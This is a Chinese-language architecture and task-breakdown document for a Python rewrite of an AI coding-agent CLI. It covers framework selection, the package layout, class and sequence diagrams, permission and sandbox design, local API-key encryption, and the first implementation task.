# delta-agent Python 版系统设计与任务分解

> 版本：v1.1 ｜ 日期：2026-12-07（v1.0：2026-11-10）｜ 作者：架构师 高见远（Gao）
> 上游输入：`docs/prd-python-rewrite.md`（许清楚，v0.2）｜ TS 版权威口径：`delta-agent/docs/architecture-glossary.md`（2026-11-09 收口版）、`docs/technical-design.md`
> 状态：待评审 ｜ 本文档仅做设计与任务分解，不含代码实现
>
> **修订记录**：
> - **v1.1（2026-12-07）**：用户拍板「**配置文件与 TS 版不互通**」——配置目录独立（用户级 `~/.delta-py/`、项目级 `.delta-py/`，与 TS 版 `~/.delta/`、`.delta/` 互不读写）；Key 加密随之取消 TS 版密文互操作并简化（K7）；同步修订 §1.2、K6/K7、§2、§3 类图、§7-3、T01/T02、N1。变更来源：用户拍板（2026-12-07）。
> - v1.0（2026-11-10）：首版。

---

## Part A：系统设计

## 1. 实现方案 + 框架选型

### 1.1 核心技术难点分析

| # | 难点 | 说明 | 应对策略 |
|---|------|------|----------|
| D1 | 四家厂商 SSE 流式差异抹平 | Anthropic `content_block_delta` 与 OpenAI 系 `tool_calls[].function.arguments` 分片结构不同；thinking 流有无不一 | 自研统一 `StreamEvent` 归一化层（对齐 TS 版 technical-design §3.2），每家 Provider 内部适配后吐统一事件 |
| D2 | ToolCall 分片累积解析 | `arguments` JSON 分散多片、可能乱序/截断/坏 JSON | 自研 `ToolCallAccumulator`（按 index 累积 + done 统一校验 + 宽松修复兜底），**这是 TS 版已验证的核心算法，Python 版按 F-05 语义等价重写** |
| D3 | 异步并发模型 | 工具并行、write 互斥、run_command 并发上限、MCP stdio 子进程管理、SSE 推送 | Python 3.11 asyncio + TaskGroup；互斥用 per-file `asyncio.Lock` 表；并发上限用 `asyncio.Semaphore` |
| D4 | SQLite 异步访问 + migration | 会话/消息/用量持久化；TS 版用 `PRAGMA user_version` 版本化 migration | aiosqlite + 自研轻量 migration runner（沿用 `PRAGMA user_version` 机制，DDL 可直接翻译 TS 版 SQL） |
| D5 | 权限/沙箱安全 | 路径逃逸（`../`、软链接）、危险命令白名单、TUI 确认卡 | 独立 `PermissionGateway` + `PathSandbox`（resolve 后强制 within-root + realpath 防软链接），确认流用事件挂起-恢复协议（CLI 与 Web 共用） |
| D6 | 行为对齐验证 | 与 TS 版执行结果可比对 | **SSE fixture 回放**：直接复用 TS 版录制的厂商 SSE 分片数据（风险表中已确认为廉价对齐手段）+ 引擎事件流快照断言 |

### 1.2 框架选型决策表

| 层 | 选型 | 理由 / 对齐 TS 版 |
|----|------|------------------|
| 语言/运行时 | Python ≥ **3.11** | TaskGroup（结构化并发）、asyncio 性能提升、`tomllib` 内置。3.10 无 TaskGroup，多进程/锁管理代码量显著增加，不建议 |
| Agent 核心 | **自研循环**（确认 PRD 倾向） | ReAct / Plan-Execute / Multi-Agent 是产品差异化能力，套框架（pydantic-ai / langgraph）会锁定执行语义且难以对齐 TS 版事件流；仅**参考** pydantic-ai 的类型化事件模型风格，不引入依赖 |
| LLM 接入 | httpx + httpx-sse + 自研 Provider 抽象 | httpx 原生 async 流式；httpx-sse 处理 `data:` 帧/`[DONE]`/CRLF 等协议细节，替代 TS 版自研 sse.ts。**不引入 LiteLLM**：ToolCall 分片解析（D2）仍需自研，LiteLLM 的统一抽象反而在厂商差异对齐上多一层黑盒 |
| 数据校验/配置 | pydantic v2 + pydantic-settings | 对齐 TS 版 zod；AgentEvent/StreamEvent/ProviderConfig/ToolCall schema 统一建模 |
| CLI | Typer + Rich | 对齐 commander；Rich 承载流式渲染/diff 彩色/进度条；M1 确认卡先用 Rich Prompt 实现，Textual（P1-19）后置 |
| TUI | Textual（P1-19 引入） | 确认卡/diff 渲染/流式光标的完整交互形态，M1 不阻塞 |
| 存储 | **aiosqlite 直连 + 自研 migration runner** | 见 §1.3 决策 6。备选 SQLAlchemy 2.0 Core async——若用户偏好 ORM 再切换，接口层已隔离不影响上层 |
| MCP | MCP 官方 Python SDK（`mcp` 包） | 与 TS 版 `@modelcontextprotocol/sdk` 同源维护，stdio + SSE transport 齐备，含 reconnect 语义 |
| Web 服务（P1-01） | FastAPI + sse-starlette + uvicorn | 纯本地 127.0.0.1 监听；SSE 推送 AgentEvent 与 CLI 消费同一事件模型 |
| ripgrep | 调用系统/随包 ripgrep 二进制 + Python 纯实现兜底 | 见 §5 待明确事项 N2 |
| Key 加密 | `cryptography`（AES-256-GCM）+ `keyring`（系统钥匙串，可用时优先） | **v1.1 简化**：配置不互通后无 TS 版密文互操作需求（见 §1.3 K7 与 N1），改为本地随机 master key 方案，不再需要 scrypt 派生、平台标识收集与 legacy secret 遍历 |
| 测试 | pytest + pytest-asyncio + respx | respx 拦截 httpx 做 SSE fixture 回放；E2E 沿用 PRD 建议（P1 阶段 Playwright，仅 Web 上线后） |
| 质量工具 | ruff + mypy + pytest-cov | 全仓统一 lint/type gate |

### 1.3 关键决策点（含推荐默认值，**均待用户确认**）

| # | 决策点（对应 PRD Q#） | **推荐默认值** | 理由 |
|---|----------------------|---------------|------|
| K1 | 异步模型（Q8） | **全异步 asyncio 内核**：引擎/Provider/工具/存储全 async；CLI 入口以 `asyncio.run()` 包裹，用户感知仍是同步 REPL | ① headless/SDK（P1-06）与 Web（P1-01）天然受益；② aiosqlite 与 MCP stdio 子进程均为异步 API；③ 同步内核 + 异步壳会造成双层抽象与 `to_thread` 桥接噪音 |
| K2 | uv workspace monorepo（Q5） | **采纳 uv + uv workspace**，`packages/{shared,core,cli,host}` 四包 | 对齐 TS 版 pnpm workspace 心智；uv 解析快、lockfile 可复现、`uvx` 发布链路顺滑 |
| K3 | 最低 Python 版本（Q4） | **≥ 3.11** | TaskGroup 是并行工具执行（P0-09）的结构化并发基础 |
| K4 | 包名/命令名（Q6） | PyPI 包名 `delta-agent-py`，CLI 命令 **`delta-py`**，模块名 `delta_agent_*` | 避免与 TS 版全局安装的 `delta` 二进制互踩；配置切换别名作为远期选项 |
| K5 | Web 控制台策略（Q3） | **方案 a：FastAPI host 后端 + 复用 TS 版 Vue 构建产物静态托管**（P1-01 再最终拍板） | Vue 前端与后端协议是 HTTP/SSE + REST，与 Python 后端重写解耦；host 仅需复刻 TS 版路由契约即可挂前端产物。省去整层前端重写 |
| K6 | SQLite/配置目录是否与 TS 版共用（Q2，**已拍板 2026-12-07**） | **方案 c：完全隔离**——用户级 `~/.delta-py/`、项目级 `<root>/.delta-py/`、DB 为 `~/.delta-py/agent.db`；文件格式沿用 TS 版相同结构（agent.md / mcp.json / skills / models.json），但 Python 版**绝不读写** TS 版的 `~/.delta/` 与项目级 `.delta/`（原 `agent-py.db` 命名不再必要，目录隔离已足够） | 配置不互通为用户拍板；完全隔离消除双版本（`delta` 与 `delta-py`）同时读写同一目录的互踩风险；原「配置文件互通（G3 旧表述）」的价值不再保留 |
| K7 | Provider Key 加密方案（v1.1 简化，不再兼容 TS 版） | **本地随机 master key + AES-256-GCM**：首次运行生成 32 字节随机 key 存 `~/.delta-py/secret.key`（0600）；`models.json` 中密文格式 `enc:v1:<iv>:<tag>:<data>`（各段 base64，无 salt 段）；系统钥匙串（keyring）可用时优先存钥匙串、文件加密兜底。**不做 TS 版密文互操作**（取消 scrypt 派生、platformMachineId 收集、legacy secret 遍历，原方案细节留档于 N1） | 配置目录独立（K6 v1.1）后与 TS 版互解密的需求不存在；随机 master key 安全性等价、实现与维护成本大幅下降 |
| K8 | Agent 循环自研 vs 套框架 | **确认自研** | 见 §1.2；框架锁定与事件流对齐成本 > 自研成本 |
| K9 | MVP 执行模式范围（Q7） | **M1-Py 仅 ReAct**，Plan-Execute/Multi-Agent 放 M3-Py（沿用 PRD 里程碑 §7 草案） | 影响约 30–40% 工作量，M1 先打通「单 Provider + ReAct + 工具 + 权限」端到端闭环 |
| K10 | 架构分层 | 对齐 TS 版 `packages/{core,shared,cli,host,web}` → Python `packages/{shared,core,cli,host,web}`，严格单向依赖 | 见 §2 |

### 1.4 总体分层架构

```
┌────────────────────────────┬──────────────────────────────┐
│ packages/cli (delta-py)    │ packages/web (Vue 产物, P1)   │
│ Typer 命令 · REPL · TUI     │ 静态托管 + HTTP/SSE 消费        │
└─────────────┬──────────────┴───────────────┬───────────────┘
              │      packages/host (FastAPI serve, P1)        │
┌─────────────▼──────────────────────────────▼───────────────┐
│                    packages/core                            │
│  ┌────────────── Agent Engine ──────────────┐               │
│  │ ReactEngine │ PlanExecute │ MultiAgent    │  EngineHub    │
│  └──────┬───────────────────────┬───────────┘               │
│   ┌─────▼────────┐   ┌──────────▼──────────┐   ┌──────────┐ │
│   │ LLM Gateway   │   │ Context Manager     │   │ Prompt   │ │
│   │ SSE/ToolCall  │   │ Budget · Compressor │   │ Assembler│ │
│   └──────┬───────┘   └─────────────────────┘   └──────────┘ │
│   ┌──────▼────────────┐ ┌───────────┐ ┌───────────────────┐│
│   │ ToolRegistry       │ │ McpManager│ │ SessionStore      ││
│   │ 11→19 内置 + MCP   │ │ stdio+SSE │ │ (aiosqlite + WAL) ││
│   │ Permission·Sandbox │ └───────────┘ └───────────────────┘│
│   └───────────────────┘                                    │
└────────────────────────────────────────────────────────────┘
                    packages/shared（事件/类型/协议）
```

---

## 2. 仓库结构（uv workspace monorepo）

> 依赖方向（**禁止反向依赖**）：`cli / host → core → shared`；`web → host`（仅 HTTP/SSE 协议）；`shared` 不依赖任何包。core 不感知 CLI 与 Web。

```
delta-agent-python/
├── pyproject.toml                     # uv workspace 根：成员声明、共享依赖组、ruff/mypy/pytest 配置
├── uv.lock
├── README.md
├── packages/
│   ├── shared/                        # delta-agent-shared —— 跨包类型/事件/协议（对齐 TS @delta/shared）
│   │   ├── pyproject.toml
│   │   └── src/delta_agent_shared/
│   │       ├── events.py              # AgentEvent / StreamEvent 统一事件模型（pydantic；与 TS 版事件同名同义，F-29）
│   │       ├── types.py               # Message / ToolCall / ToolResult / Usage / RunContext / EngineMode / SessionKind
│   │       ├── config.py              # ~/.delta-py/ 与 .delta-py/ 路径文件名约定（FILES 常量；v1.1：与 TS 版不互通，互不读写）
│   │       └── errors.py              # DeltaError 错误分类 + CLI 退出码协议（0–5，P1-06 先定契约）
│   ├── core/                          # delta-agent-core —— Agent 核心（对齐 TS @delta/core）
│   │   ├── pyproject.toml
│   │   └── src/delta_agent_core/
│   │       ├── engine/                # 执行引擎（对齐 TS src/engine/）
│   │       │   ├── hub.py             # EngineHub：按 EngineMode 四路分派（对齐 TS server/hub.ts 分派语义）
│   │       │   ├── react.py           # ReactEngine 主循环（P0-01）
│   │       │   ├── plan_execute.py    # PlanExecuteEngine（P0-10，M3）
│   │       │   ├── multi_agent.py     # MultiAgentEngine：编排器/Worker Pool/检查者（P0-11，M3）
│   │       │   └── mode_prompt.py     # 模式提示词段（EngineMode 定义，对齐 TS engine/mode-prompt.ts）
│   │       ├── llm/                   # 模型接入层（对齐 TS src/llm/）
│   │       │   ├── provider.py        # LLMProvider 抽象 + ChatRequest/ModelInfo
│   │       │   ├── sse.py             # httpx-sse 封装 + 断流重试（指数退避 ×3）
│   │       │   ├── toolcall_accum.py  # ToolCallAccumulator 分片累积解析（P0-06，对齐 F-05）
│   │       │   └── providers/         # anthropic.py / openai_compat.py（DeepSeek/Qwen 复用）/ __init__.py
│   │       ├── providers/             # Provider 配置管理（对齐 TS ProviderRegistry，technical-design §3.4）
│   │       │   ├── registry.py        # ProviderRegistry：CRUD/启停排序/连通性测试（P0-05）
│   │       │   └── keystore.py        # KeyStore：keyring 钥匙串优先 + 随机 master key + AES-256-GCM 文件（K7 v1.1 简化，无 TS 版互操作）
│   │       ├── tools/                 # 工具体系（对齐 TS src/tools/）
│   │       │   ├── base.py            # AgentTool 抽象 + ToolContext + Danger 档位
│   │       │   ├── registry.py        # ToolRegistry：登记/并行执行/write 互斥/run_command 信号量（P0-09）
│   │       │   ├── permissions.py     # TOOL_CAPABILITY 能力档 + PermissionGateway（P0-15）
│   │       │   ├── sandbox.py         # PathSandbox：resolve+realpath within-root 校验（P0-16）
│   │       │   └── builtin/           # 11 个 MVP 内置工具（见 §4 共享知识，对齐 glossary §15 子集）
│   │       ├── mcp/                   # MCP 客户端与桥接（对齐 TS src/mcp/，F-48）
│   │       │   ├── manager.py         # McpManager：连接生命周期/重连×3/不可用摘除
│   │       │   └── bridge.py          # MCP 工具 → AgentTool 桥接（mcp__* 命名约定）
│   │       ├── prompts/               # 提示词组装（对齐 TS src/prompt/，P0-12/13）
│   │       │   ├── assembler.py       # PromptAssembler：L1–L7 分层 + 静态段 hash 缓存
│   │       │   ├── layers.py          # Identity/Environment/Project/Tools/Skills/Memory/Session 七层
│   │       │   └── overrides.py       # 三级覆盖：builtin < 项目 .delta-py/ < 会话；Identity locked
│   │       ├── context/               # 预算与压缩（对齐 TS src/context/，P0-02/03）
│   │       │   ├── budget.py          # BudgetManager：会话级 200k tokens / ¥5，轮前检查
│   │       │   ├── compressor.py      # ContextCompressor：80% 触发/55% 目标/最近 6 轮保留
│   │       │   └── token_est.py       # token 估算（中文 1 tok/字、英文 3 chars/tok 口径）
│   │       ├── session/               # 会话/存储（对齐 TS src/session/，P0-14）
│   │       │   ├── db.py              # aiosqlite 连接管理 + WAL + 事务
│   │       │   ├── migrations.py      # MigrationRunner：PRAGMA user_version 版本化迁移
│   │       │   ├── store.py           # SessionStore：projects/sessions/messages/compactions/usage CRUD + 软删除
│   │       │   ├── service.py         # SessionService：open_session/send/resume（core↔host 共享接口）
│   │       │   └── tasks.py           # PlanTaskStore（M3，P0-10/11；与未来 worker_tasks 禁止合并——glossary §3/§4）
│   │       ├── memory/                # 记忆分层（P1-02，M4：l1.py/l2.py/l3.py）
│   │       ├── skills/                # Skills（P1-03，M4：loader.py/layered.py）
│   │       └── server/                # M3 起会话库收口：SessionHub + 只读 API（对齐 TS core/server，供 host 消费）
│   ├── cli/                           # delta-agent-cli —— 命令 delta-py（对齐 TS @delta/cli）
│   │   ├── pyproject.toml
│   │   └── src/delta_agent_cli/
│   │       ├── main.py                # Typer 入口（app = typer.Typer）
│   │       ├── commands/              # chat/resume/models/mcp/serve 等（M1：chat/resume/models）
│   │       ├── repl.py                # 交互式 REPL（Rich 流式渲染、斜杠命令骨架）
│   │       ├── confirm_card.py        # 确认卡（M1 Rich Prompt：允许/拒绝/编辑参数；P1-19 升级 Textual）
│   │       ├── headless.py            # headless 单发模式（P1-06 完整协议，M1 先留 --json 骨架）
│   │       └── ui/                    # 流式渲染器（text_delta/thinking_delta/diff 彩色）
│   ├── host/                          # delta-agent-host —— serve 运行时（对齐 TS @delta/host，P1-01）
│   │   ├── pyproject.toml
│   │   └── src/delta_agent_host/
│   │       ├── app.py                 # FastAPI 装配：路由挂载 + 生命周期（core SessionHub 持有）
│   │       ├── sse.py                 # sse-starlette：AgentEvent → text/event-stream
│   │       └── static.py              # Vue 构建产物静态托管（K5 方案 a）
│   └── web/                           # 前端（P1-01 落地时再定：复用 TS 版 Vue 产物为 assets 目录，或独立 Vue 包）
├── tests/
│   ├── fixtures/                      # fake provider 剧情定义 + 厂商 SSE 分片用例（Python 自录，respx 回放；见 §7-6）
│   ├── unit/                          # 各模块单测（engine/llm/tools/context/session 镜像分包）
│   └── e2e/                           # CLI 冒烟（DELTA_FAKE_PROVIDER + 隔离 HOME，对齐 TS 版 e2e-cli.mjs 机制）
├── docs/                              # 本文档、PRD 及后续模块设计文档
├── scripts/                           # fake provider 场景对齐脚本（DELTA_FAKE_PROVIDER 场景语义）、发布脚本
└── .github/workflows/ci.yaml          # matrix：macos-latest + windows-latest（对齐 TS 版双平台 CI）
```

---

## 3. 数据结构和接口（类图）

> 与 TS 版模块映射以 `note` 标注。M1-Py 范围内的类为实线设计；M3/M4 类只定接口形状。

```mermaid
classDiagram
    %% ============ shared：事件与类型（TS: packages/shared/src/index.ts）============
    class StreamEvent {
        <<pydantic, TS: StreamEvent>>
        +type: Literal
        +text: str?
        +index: int?
        +id: str?
        +name: str?
        +args_delta: str?
        +input_tokens: int?
        +output_tokens: int?
    }
    class AgentEvent {
        <<pydantic, TS: AgentEvent>>
        +type: Literal
        +turn: int?
        +call: ToolCall?
        +result: ToolResult?
        +used_pct: float?
        +usage: UsageSummary?
        +error: AgentError?
    }
    class ChatRequest {
        +messages: list~Message~
        +tools: list~ToolSpec~
        +model: str
        +params: GenParams
    }

    %% ============ llm：Provider 抽象（TS: packages/core/src/llm/）============
    class LLMProvider {
        <<abstract, TS: technical-design §3.1>>
        +str provider_id
        +chat(req: ChatRequest) AsyncIterator~StreamEvent~
        +list_models() list~ModelInfo~
        +estimate_tokens(messages) int
    }
    class AnthropicProvider {
        content_block_delta 归一化
    }
    class OpenAICompatProvider {
        DeepSeek / Qwen 复用同一实现
    }
    class ToolCallAccumulator {
        <<TS: technical-design §3.2, F-05>>
        -dict~int, _AccumBuf~ buf
        +ingest(ev: StreamEvent) list~ToolCall~
        +finalize() list~ToolCall~ 宽松修复兜底
    }
    class SseClient {
        <<TS: src/llm/sse.ts>>
        +stream(url, headers, body) AsyncIterator~StreamEvent~
        断流重试 ×3 指数退避
    }
    LLMProvider <|-- AnthropicProvider
    LLMProvider <|-- OpenAICompatProvider
    LLMProvider ..> SseClient : uses
    LLMProvider ..> ChatRequest : consumes
    ToolCallAccumulator ..> StreamEvent : ingests

    %% ============ providers：配置管理（TS: technical-design §3.4 ProviderRegistry）============
    class ProviderRegistry {
        <<TS: src/llm/registry>>
        +list() list~ProviderConfig~
        +upsert(cfg: ProviderConfig, key: str?)
        +remove(id: str)
        +test(id: str) TestResult 连通性
        +resolve(id: str) LLMProvider
    }
    class KeyStore {
        <<K7 决策（v1.1 简化）>>
        +get(id: str) str
        +set(id: str, key: str)
        keyring 优先 / master key + AES-256-GCM 文件
    }
    class ProviderConfig {
        +id: str
        +type: ProviderType
        +base_url: str
        +default_model: str
        +enabled: bool
        +order: int
    }
    ProviderRegistry --> KeyStore : 读写 Key
    ProviderRegistry ..> LLMProvider : resolve 创建
    ProviderRegistry o-- ProviderConfig : ~/.delta-py/models.json

    %% ============ tools：工具体系（TS: packages/core/src/tools/）============
    class AgentTool {
        <<abstract, TS: technical-design §4.1>>
        +str name
        +str description
        +JsonSchema schema
        +Danger danger: safe|confirm|yolo_only
        +execute(args: dict, ctx: ToolContext) ToolResult
    }
    class BuiltinTool_read_file { }
    class BuiltinTool_write_file { }
    class BuiltinTool_run_command { 全局并发 ≤2 }
    class McpToolBridge {
        <<TS: src/mcp/, F-48>>
        +name 前缀 mcp__server__tool
        +delegate(client, tool)
    }
    class ToolRegistry {
        <<TS: ToolRegistry>>
        +register_builtins()
        +attach_mcp(cfg: McpServerConfig)
        +execute_all(calls) list~ToolResult~ 并行
        -dict~str, asyncio.Lock~ file_locks
        -Semaphore cmd_sem
    }
    class PermissionGateway {
        <<P0-15, TS: src/tools/permissions.ts>>
        +TOOL_CAPABILITY: dict
        +check(tool, args, ctx) Decision
        +request_confirm(call) ConfirmResult 挂起-恢复
    }
    class PathSandbox {
        <<P0-16, TS: technical-design §4.2>>
        +assert_inside(root, path) 防逃逸/软链接
        +command_allowlist(cmd) bool
    }
    class ToolContext {
        <<TS: src/tools/types.ts ToolContext>>
        +session_id: str
        +project_id: str
        +abort: asyncio.Event
    }
    AgentTool <|-- McpToolBridge
    AgentTool <|-- BuiltinTool_read_file
    AgentTool <|-- BuiltinTool_write_file
    AgentTool <|-- BuiltinTool_run_command
    ToolRegistry o-- AgentTool : 登记（内置 + MCP 统一注册）
    ToolRegistry --> PermissionGateway : 执行前校验
    ToolRegistry --> PathSandbox : 路径/命令校验
    AgentTool ..> ToolContext : consumes

    %% ============ mcp（TS: packages/core/src/mcp/）============
    class McpManager {
        <<TS: McpManager, F-48>>
        -dict~str, McpClient~ clients
        +connect(cfg) 使用官方 mcp SDK
        +register_into(registry: ToolRegistry)
        +reconnect 断线 ×3 / 摘除不可用
    }
    McpManager ..> ToolRegistry : attach
    McpManager ..> McpToolBridge : creates

    %% ============ engine：执行引擎（TS: packages/core/src/engine/ + server/hub.ts 分派）============
    class AgentEngine {
        <<abstract, TS: technical-design §2.2>>
        +run(input: RunInput, ctx: RunContext) AsyncIterator~AgentEvent~
    }
    class ReactEngine {
        <<P0-01, TS: ReActLoop>>
        Thought → Action → Observation
        异常自愈重试（上限可配）
    }
    class PlanExecuteEngine {
        <<P0-10, M3>>
        Planner DAG + 拓扑分层并行
    }
    class MultiAgentEngine {
        <<P0-11, M3>>
        编排器/WorkerPool/检查者闭环
    }
    class EngineHub {
        <<TS: server/hub.ts 四路分派>>
        +dispatch(mode: EngineMode, input, ctx) AsyncIterator~AgentEvent~
    }
    AgentEngine <|-- ReactEngine
    AgentEngine <|-- PlanExecuteEngine
    AgentEngine <|-- MultiAgentEngine
    EngineHub o-- AgentEngine : 按 EngineMode 分派

    %% ============ context：预算与压缩（TS: packages/core/src/context/）============
    class BudgetManager {
        <<P0-02, TS: BudgetState 双层>>
        +check(ctx) GuardResult 轮前检查
        +record(u: UsageDelta)
        会话级 200k tok / ¥5
    }
    class ContextCompressor {
        <<P0-03, TS: Compressor>>
        +maybe_compact(session) CompactResult
        80% 触发 / 55% 目标 / 保 6 轮
    }
    class TokenEstimator {
        <<P0-02>>
        +estimate(text) int
    }
    ContextCompressor --> TokenEstimator
    BudgetManager --> TokenEstimator

    %% ============ prompts：提示词组装（TS: packages/core/src/prompt/）============
    class PromptAssembler {
        <<P0-12/13, TS: PromptAssembler>>
        -list~PromptLayer~ layers
        +assemble(overrides) SystemPrompt
        -dict~str, str~ static_cache 静态段 hash 缓存
    }
    class PromptLayer {
        <<abstract>>
        +id: LayerId L1..L7
        +build(ctx) PromptSection
    }
    class OverrideResolver {
        <<P0-13, TS: 三级覆盖>>
        +resolve(builtin, project, session) OverrideSet
        Identity 层 locked 不可覆盖
    }
    PromptAssembler o-- PromptLayer : L1–L7 有序组装
    PromptAssembler --> OverrideResolver

    %% ============ session：存储层（TS: packages/core/src/session/）============
    class SessionStore {
        <<P0-14, TS: session/store.ts>>
        +create_project / list_sessions
        +append_message(session_id, msg)
        +append_usage / list_messages
        +soft_delete / restore / purge
        WAL 模式 / 软删除 deleted_at
    }
    class MigrationRunner {
        <<P0-14, TS: migrations.ts>>
        +current_version() PRAGMA user_version
        +apply_all() 顺序执行迁移
    }
    class SessionService {
        <<TS: session/service.ts>>
        +open_session(project_id, session_id?) SessionHandle
        +send(session_id, input) AsyncIterator~AgentEvent~
        +resume(session_id) 历史恢复进上下文
    }
    class PlanTaskStore {
        <<M3, TS: session/tasks.ts, glossary §3>>
        queued→running→completed|failed|canceled
        租约/心跳
    }
    class SessionHub {
        <<M3/M4, TS: core/server/hub.ts>>
        运行中会话注册表 + 事件扇出
    }
    SessionStore --> MigrationRunner
    SessionService --> SessionStore
    SessionService ..> EngineHub : send 时 dispatch
    SessionService --> SessionHub
    PlanExecuteEngine ..> PlanTaskStore : M3 节点持久化

    %% ============ 跨层协作 ============
    ReactEngine --> PromptAssembler : 每轮组装
    ReactEngine --> LLMProvider : chat [SSE]
    ReactEngine --> ToolCallAccumulator
    ReactEngine --> ToolRegistry : execute_all
    ReactEngine --> BudgetManager : 轮前检查
    ReactEngine --> ContextCompressor : ≥80% 触发
```

---

## 4. 程序调用流程（时序图）

### 4.1 时序图①：CLI 发起一次 ReAct 会话（含权限校验、工具调用、MCP）

```mermaid
sequenceDiagram
    autonumber
    participant U as 用户(终端)
    participant CLI as delta-py CLI<br/>(REPL/Rich 渲染)
    participant Svc as SessionService(core)
    participant Hub as EngineHub
    participant E as ReactEngine
    participant PA as PromptAssembler
    participant LLM as AnthropicProvider
    participant ACC as ToolCallAccumulator
    participant GW as PermissionGateway
    participant TR as ToolRegistry
    participant MCP as McpManager
    participant DB as SessionStore(aiosqlite)

    U->>CLI: 自然语言输入（或 delta-py chat "任务"）
    CLI->>DB: create_session / append(user 消息)
    CLI->>Svc: send(session_id, input)
    Svc->>Hub: dispatch(mode=react, input, ctx)
    Hub->>E: run(input, ctx)

    loop 每轮（turn < maxTurns=50）
        E->>E: BudgetManager.check 轮前预算检查
        alt 预算耗尽
            E-->>CLI: budget_warning → 终止摘要
        end
        E->>PA: assemble(overrides)（静态段 hash 命中复用）
        PA-->>E: SystemPrompt(L1–L7 + 模式段)
        E->>LLM: chat(messages, tools) [SSE 流式]
        LLM-->>ACC: StreamEvent 分片(text/thinking/tool_call_delta/usage)
        ACC-->>E: finalize → ToolCall 列表（JSON 校验 + 宽松修复）

        alt 无 tool_calls（纯文本终止）
            E-->>CLI: text_delta 流 → done(usage)
        else 有 tool_calls
            E->>GW: check(tool, args) 逐个校验（TOOL_CAPABILITY 三档）
            alt danger=confirm
                GW-->>CLI: 确认请求（挂起事件）
                CLI->>U: TUI 确认卡：允许/拒绝/编辑参数
                U-->>GW: 用户决定
            end
            GW-->>TR: 放行调用（含 PathSandbox 路径/白名单校验）
            TR->>MCP: mcp__* 调用委托 McpToolBridge
            MCP-->>TR: MCP 工具结果
            TR-->>E: ToolResult（并行执行；write 按文件互斥；run_command 信号量 ≤2）
            E->>DB: append(assistant + tool 结果消息)
        end

        E->>E: ContextCompressor：tokens ≥ 80% 窗口？
        alt 触发压缩
            E-->>CLI: compact_start / compact_done(saved)
        end
    end
    E-->>CLI: done(usage 汇总)
    CLI->>DB: append_usage(本轮 input/output/cost)
```

### 4.2 时序图②：host/Web 控制台 SSE 流式会话链路（P1-01）

```mermaid
sequenceDiagram
    autonumber
    participant B as 浏览器(Vue 构建产物)
    participant H as FastAPI host<br/>(127.0.0.1)
    participant Svc as SessionService(core)
    participant Hub as EngineHub
    participant E as ReactEngine
    participant LLM as LLMProvider
    participant TR as ToolRegistry
    participant DB as SessionStore

    B->>H: POST /api/projects/{pid}/sessions（创建会话）
    H->>Svc: open_session(pid)
    Svc->>DB: insert sessions 行
    Svc-->>H: SessionHandle(session_id)
    H-->>B: 201 {session_id}

    B->>H: POST /api/sessions/{id}/messages（发起任务）
    H->>Svc: send(session_id, input)
    Svc->>Hub: dispatch(mode=react, input, ctx)
    Hub->>E: run(input, ctx)
    H-->>B: text/event-stream（SSE 订阅建立）

    loop 每轮
        E->>LLM: chat(messages, tools) [SSE]
        LLM-->>E: StreamEvent 分片流
        E->>TR: execute_all(tool_calls)（确认流经 Web 推送确认卡）
        TR-->>E: ToolResult
        E-->>Svc: AgentEvent 流(text_delta/tool_result/compact/budget…)
        Svc-->>H: 事件入队（SessionHub 扇出）
        H-->>B: SSE: data: {AgentEvent}
        B->>B: 增量渲染消息流
    end

    E-->>Svc: done(usage)
    Svc->>DB: append_usage / 会话状态更新
    Svc-->>H: session close
    H-->>B: event: done → 关闭流

    opt 恢复会话
        B->>H: GET /api/sessions/{id}/messages?after_seq=N
        H->>Svc: resume
        Svc->>DB: 读取历史进上下文
    end
```

---

## Part B：任务分解

## 5. 依赖包列表（uv 管理，根 pyproject 声明 + 各包按需引用）

| 包 | 用途 | 所属 | 里程碑 |
|----|------|------|--------|
| `python >= 3.11` | 运行时基线 | 全部 | M1 |
| `httpx` | async HTTP 客户端（LLM SSE、连通性测试、web_fetch） | core | M1 |
| `httpx-sse` | SSE `data:` 帧协议解析（对齐 TS sse.ts 职责） | core | M1 |
| `pydantic >= 2` | 事件/配置/ToolCall schema 建模与校验 | shared/core | M1 |
| `pydantic-settings` | 环境变量/配置文件加载 | shared/core | M1 |
| `aiosqlite` | 异步 SQLite（WAL、事务、FTS5 原生可用） | core | M1 |
| `typer` | CLI 命令框架（对齐 commander） | cli | M1 |
| `rich` | 终端流式渲染 / diff 彩色 / 确认卡（M1 形态） | cli | M1 |
| `textual` | 完整 TUI（确认卡/diff 卡/流式光标，P1-19） | cli | M4 |
| `mcp` | MCP 官方 Python SDK（stdio + SSE transport） | core | M2 |
| `cryptography` | AES-256-GCM Key 加密文件（K7） | core | M1 |
| `keyring` | macOS Keychain / Windows Credential Manager | core | M1 |
| `fastapi` + `sse-starlette` + `uvicorn` | Web host（SSE 推送 + 静态托管） | host | M4 |
| dev：`pytest` `pytest-asyncio` `respx` `pytest-cov` | 单测/异步测试/SSE fixture 回放/覆盖率 | 全部 | M1 |
| dev：`ruff` `mypy` | lint + 类型门禁 | 全部 | M1 |
| dev：`playwright`(pytest 插件) | Web E2E | host/web | M4 |

> 发布：`uv build` 产 wheel，用户侧 `pipx install delta-agent-py` 或 `uvx delta-agent-py`（P0-17）。

## 6. 任务列表（按依赖排序，映射 PRD 需求编号）

> 说明：M1-Py 拆为 T01–T05 五个可直接开工的任务（每个任务按模块分组、≥3 文件，遵循「基础设施任务先行」）；T06–T08 为 M2/M3/M4 粗粒度阶段任务，开工前需再分解。最终任务列表共 **8 个（T01–T08）**。

| Task ID | 任务名 | Source Files（相对路径） | 前置依赖 | 交付内容（映射 PRD） | 优先级 |
|---------|--------|--------------------------|----------|----------------------|--------|
| **T01** | **项目基础设施 + shared 协议层** | `pyproject.toml`(workspace 根)、`uv.lock`、`packages/shared/pyproject.toml`、`packages/shared/src/delta_agent_shared/{events,types,config,errors}.py`、`packages/core/pyproject.toml`、`packages/cli/pyproject.toml`、`packages/host/pyproject.toml`、`.github/workflows/ci.yaml`、`tests/unit/shared/`、`scripts/fake-provider-scenes.py` | 无（首个任务） | uv workspace 四包骨架；AgentEvent/StreamEvent/ToolCall/Usage pydantic 模型（与 TS 版同名同义）；`~/.delta-py/` 独立路径约定（config.py，含 `agent.db`——K6 v1.1 完全隔离，与 TS 版 `~/.delta/`、`.delta/` 互不读写）；DeltaError 分层 + 退出码 0–5 契约；CI matrix（macos+windows）；fake provider 场景定义对齐脚本（`DELTA_FAKE_PROVIDER` 机制：scripted/error/burn，对齐 TS 版 e2e-cli.mjs 语义）→ **P0-17（部分）、P1-06（契约）** | P0 |
